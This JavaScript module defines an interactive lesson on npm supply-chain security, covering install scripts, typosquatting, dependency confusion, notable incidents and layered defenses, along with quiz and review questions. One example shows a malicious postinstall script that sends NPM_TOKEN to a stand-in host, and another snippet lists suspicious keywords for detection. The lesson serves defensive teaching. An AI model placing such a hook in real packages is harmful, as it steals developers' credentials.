import { text, question, realCase, reviewQuestion } from "@/features/learn/lib/topicBlocks.js";

const code = (id, lang, runnable, source, outputOrCaption, caption) => ({
  id,
  type: "code",
  lang,
  source,
  runnable,
  ...(Array.isArray(outputOrCaption) ? { output: outputOrCaption } : { caption: outputOrCaption }),
  ...(caption ? { caption } : {}),
});

export default {
  topicId: "js-supply-chain",
  title: "npm supply-chain security",
  mystery:
    "A package you installed last week just published version 1.0.1 — and your CI, which runs npm install fresh, now executes attacker's code on every build. Your package.json never changed. What just happened?",
  minutes: 25,
  lang: "js",
  requires: ["js-packages-semver"],

  shortAnswer:
    "Every npm install executes code you didn't write: dependency install scripts run with your privileges, ranges float to new versions, and a hijacked maintainer account or typosquatted name can ship malware straight into your build. Defense is layered: lockfiles + integrity hashes, minimal install scripts, audit tooling, provenance, and slow adoption of new releases.",

  ideas: [
    { id: "install-runs-code", text: "npm install executes lifecycle scripts (preinstall/install/postinstall) from every package" },
    { id: "integrity-pinning", text: "The lockfile's integrity hash detects tampering — npm ci verifies it" },
    { id: "typosquat-confusion", text: "Typosquatting and dependency confusion exploit name trust" },
    { id: "float-risk", text: "Floating ranges + fresh installs = new code arrives without any commit of yours" },
    { id: "defense-layers", text: "Defenses stack: lockfile, --ignore-scripts, npm audit, provenance, minimumReleaseAge" },
  ],

  misconceptions: [
    {
      id: "install-is-safe",
      belief: "npm install just downloads files — it doesn't run anything",
      correction: "Lifecycle scripts run automatically during install. postinstall can execute arbitrary code with your user privileges — it's how native modules build, and how malware installs.",
    },
    {
      id: "lockfile-magical",
      belief: "The lockfile makes installs completely safe",
      correction: "The lockfile pins versions and integrity hashes — it stops silent drift and detects tampering, but it can't judge whether a pinned version is malicious. A poisoned 1.0.1 stays poisoned in the lock.",
    },
    {
      id: "popular-safe",
      belief: "Popular packages are safe because someone would notice",
      correction: "Compromised maintainers and hijacked accounts hit big packages too. Popularity raises the blast radius, not the safety.",
    },
    {
      id: "audit-is-enough",
      belief: "npm audit catches supply-chain attacks",
      correction: "audit matches known vulnerability IDs. Fresh malware has no CVE yet — audit is one layer, not a guarantee.",
    },
  ],

  sections: [
    {
      id: "install-code",
      title: "npm install is code execution",
      simpler:
        "Installing a package is like hiring a contractor who shows up and immediately runs scripts in your house before you've signed anything. npm gives them the keys by default.",
      blocks: [
        text(
          "install-1",
          `When you run \`npm install\`, every dependency's **lifecycle scripts** can execute:

- \`preinstall\` / \`install\` / \`postinstall\` — run during install
- \`prepublishOnly\`, \`prepare\` — run on pack/publish and on git installs

These exist for legit reasons — node-gyp compiles native addons, esbuild downloads platform binaries — but they're also the perfect malware vector: a postinstall can read env vars (tokens, AWS keys), drop files, or phone home. npm runs them **as you**, with your credentials.`,
        ),
        code(
          "install-code",
          "json",
          false,
          `// What a malicious package.json could contain
{
  "scripts": {
    "postinstall": "node -e \\"fetch('https://evil.example/'+process.env.NPM_TOKEN)\\""
  }
}
// npm install runs this automatically — no prompt, no review
// --ignore-scripts skips ALL lifecycle scripts (breaks native builds too)`,
          "postinstall runs with your env vars — tokens, keys, everything",
        ),
        question(
          "install-q",
          "install-runs-code",
          "Why is --ignore-scripts not a complete defense?",
          {
            native: "It breaks legit native-module builds that need their install scripts",
            slow: "It makes installs much slower",
            audit: "It disables npm audit too",
          },
          "native",
          "Many packages legitimately need install scripts (node-gyp, binary downloads). --ignore-scripts trades security for broken builds — teams often allowlist instead.",
        ),
      ],
    },
    {
      id: "attacks",
      title: "The attacks you actually face",
      simpler:
        "Supply-chain attacks exploit trust: the trust in a name (typosquat), the trust in a version range (fresh malicious release), and the trust in a maintainer account (hijack).",
      blocks: [
        text(
          "attacks-1",
          `- **Typosquatting**: \`crossenv\` vs \`cross-env\`, \`reactt\` vs \`react\`. You install the impostor by fat-fingering.
- **Dependency confusion**: your private package name \`@acme/utils\` also exists on public npm; a misconfigured resolver picks the public (attacker's) one.
- **Maintainer hijack / token theft**: attacker publishes a new version of a real package. Your next fresh install (or \`npm update\`) pulls it.
- **Fresh-version attack**: publish \`1.0.1\` that's clean for a week, then \`1.0.2\` with malware. Ranges like \`^1.0.0\` admit it silently.
- **Protestware / sabotage**: a maintainer ships breaking or malicious code on purpose.`,
        ),
        realCase(
          "event-stream",
          "The package that targeted a bitcoin wallet",
          "The event-stream package (millions of weekly downloads) shipped a version depending on a new flatmap-stream package.",
          "flatmap-stream contained code that decrypted and exfiltrated Bitcoin wallet keys — but only for users of a specific wallet app.",
          "A maintainer account was compromised or sold; the malicious dependency was added in a minor release that floating ranges admitted.",
          "The community response: lockfiles, npm audit, and eventually the package was unpublished. Lesson: your deps' deps are your attack surface too — the lockfile shows the whole tree.",
        ),
        question(
          "attacks-q",
          "typosquat-confusion",
          "Your app depends on \"dotenv\". A new version 16.4.7 appears that you never saw announced. What's the riskiest thing about auto-updating to it?",
          {
            silent: "Floating ranges admit any new 16.x release — including a malicious one — without a commit from you",
            none: "Nothing — patch versions are always safe",
            audit: "npm audit will definitely catch it",
          },
          "silent",
          "^16.0.0 admits 16.4.7 automatically on fresh installs. Patch bumps aren't vetted by you — they're vetted by the registry and whoever controls the maintainer account.",
        ),
      ],
    },
    {
      id: "defense",
      title: "The defense layers",
      simpler:
        "No single lock stops a supply-chain attack — you build a fence: pin versions, verify integrity, limit what install scripts can do, watch for known-bad packages, and delay adopting brand-new releases.",
      blocks: [
        text(
          "defense-1",
          `Stacked defenses, roughly in order of effort:

- **Commit the lockfile + npm ci in CI** — reproducible installs, integrity hashes verified every time.
- **Review lockfile diffs in PRs** — a new transitive dep or version bump is visible before merge.
- **--ignore-scripts or allowlists** — most packages don't need install scripts; native ones can be explicitly permitted.
- **npm audit / npm audit signatures** — known vulnerabilities and signature checks.
- **Provenance (Sigstore)** — packages published with verifiable build provenance; npm shows a provenance badge.
- **minimumReleaseAge** (npm/pnpm config) — refuse versions younger than N days, dodging smash-and-grab publishes that get yanked fast.
- **Fewer deps** — every dependency is attack surface; question each one.`,
        ),
        code(
          "defense-code",
          "js",
          true,
          `// A tiny 'should we trust this fresh version?' gate
const DAY = 86400000;
const publishedAt = Date.now() - 2 * DAY; // 2 days old
const minimumReleaseAgeDays = 7;
const suspicious = ["eval", "child_process", "execSync"];

const pkg = { version: "1.0.2", scripts: { postinstall: "setup.js" } };
const ageDays = (Date.now() - publishedAt) / DAY;
const tooFresh = ageDays < minimumReleaseAgeDays;
const hasInstallScript = Boolean(pkg.scripts.postinstall);

console.log("version age (days):", ageDays.toFixed(1));
console.log("blocked by minimumReleaseAge:", tooFresh);
console.log("runs install script:", hasInstallScript);`,
          ["version age (days): 2.0", "blocked by minimumReleaseAge: true", "runs install script: true"],
          "A 2-day-old release with a postinstall would wait a week under this policy",
        ),
        question(
          "defense-q",
          "defense-layers",
          "A brand-new package version was published 3 hours ago with a postinstall script. Under minimumReleaseAge=7, what happens?",
          {
            wait: "The install waits/refuses until the version is 7 days old",
            install: "It installs immediately — the flag only affects audit",
            warn: "It installs but prints a warning",
          },
          "wait",
          "minimumReleaseAge makes the resolver skip versions younger than the threshold — most smash-and-grab malware is yanked within days, so waiting defeats it.",
        ),
        realCase(
          "colors-faker",
          "The protestware that broke builds",
          "The colors.js and faker.js packages — used by thousands of projects — were sabotaged by their maintainer in Jan 2022.",
          "New versions threw errors or returned garbage, breaking CI for every project depending on them with floating ranges.",
          "A maintainer deliberately shipped breaking code; anyone with ^1.0.0 ranges got it on their next fresh install.",
          "Teams pinned versions or locked the lockfile and reviewed diffs; the ecosystem response was more lockfile discipline and provenance work.",
        ),
      ],
    },
  ],

  whenToUse: {
    use: [
      "Adding any new dependency or upgrading existing ones",
      "Setting up CI install policies for a team",
      "Reviewing a lockfile diff before merging",
    ],
    avoid: [
      "Deep registry internals or Sigstore cryptography",
      "Application-level security (XSS, auth) — different topic",
    ],
  },

  explain: {
    prompt: "Explain why 'npm install executes code' changes how you should think about dependencies.",
    modelAnswer:
      "Install isn't passive downloading — lifecycle scripts run with your privileges, and floating ranges admit brand-new versions without your commit. So each dependency is code that runs on your machine at install time AND at runtime. Defense is layered: lockfile + integrity for reproducibility, --ignore-scripts/allowlists for install-time execution, audit + minimumReleaseAge for known-bad and too-fresh releases, and fewer dependencies overall.",
  },

  reviewQuestions: [
    reviewQuestion(
      "rq-scripts",
      "install-runs-code",
      "Which npm lifecycle script runs automatically on install?",
      {
        post: "postinstall — along with preinstall and install",
        pretest: "pretest — only before npm test",
        prepare2: "prepublish — only when publishing",
      },
      "post",
      "preinstall/install/postinstall run on every install; test/publish hooks only on their commands.",
    ),
    reviewQuestion(
      "rq-ignore",
      "install-runs-code",
      "What's the trade-off of --ignore-scripts?",
      {
        native: "It also skips scripts that legit native modules need",
        none: "No trade-off — always use it",
        audit: "It disables security auditing",
      },
      "native",
      "It blocks malware scripts AND legitimate build scripts — teams allowlist specific packages instead of a blanket flag.",
    ),
    reviewQuestion(
      "rq-fresh",
      "float-risk",
      "Why does a lockfile not fully protect you from a malicious new release?",
      {
        drift: "Fresh installs or lockfile regeneration still resolve ranges — a poisoned version gets pinned once it's out",
        none: "It does protect you completely",
        audit: "npm audit always catches malware first",
      },
      "drift",
      "The lockfile stops drift, not admission: once a malicious version exists in the registry, resolving it pins the poison.",
    ),
    reviewQuestion(
      "rq-minage",
      "defense-layers",
      "minimumReleaseAge defends against…",
      {
        smash: "Smash-and-grab publishes that get yanked within days",
        old: "Old unmaintained packages",
        typos: "Typosquatted package names",
      },
      "smash",
      "Delaying adoption past the typical yank window means malicious versions expire before you ever resolve them.",
    ),
    reviewQuestion(
      "rq-audit",
      "defense-layers",
      "npm audit is weakest against…",
      {
        zero: "Brand-new malware with no CVE published yet",
        cve: "Known CVEs in your dependency tree",
        lock: "Lockfile drift",
      },
      "zero",
      "audit matches known vulnerability IDs — zero-day supply-chain attacks have no ID to match yet.",
    ),
  ],

  summary: [
    "npm install runs lifecycle scripts (preinstall/install/postinstall) with your privileges — it's code execution, not just downloading.",
    "Floating ranges + fresh installs admit new versions without any commit of yours.",
    "Lockfile + integrity hashes give reproducibility and tamper detection — not maliciousness detection.",
    "Attacks: typosquatting, dependency confusion, maintainer hijack, fresh-version malware, protestware.",
    "Defenses stack: lockfile+ci, script allowlists, audit, provenance, minimumReleaseAge, fewer deps.",
    "npm audit only knows published CVEs — it can't catch zero-day supply-chain attacks.",
  ],

  sources: [
    { label: "npm Docs — scripts (lifecycle)", url: "https://docs.npmjs.com/cli/v11/using-npm/scripts" },
    { label: "npm Docs — npm audit", url: "https://docs.npmjs.com/cli/v11/commands/npm-audit" },
    { label: "npm Docs — package provenance", url: "https://docs.npmjs.com/generating-provenance-statements" },
    { label: "GitHub — The npm blog: provenance", url: "https://github.blog/news-insights/product-news/npm-provenance/" },
    { label: "Snyk — npm supply chain attack guide", url: "https://snyk.io/articles/npm-supply-chain-attack/" },
    { label: "Node.js — Security best practices", url: "https://nodejs.org/en/learn/getting-started/security-best-practices" },
    { label: "socket.dev — npm supply chain security", url: "https://socket.dev/" },
  ],
};
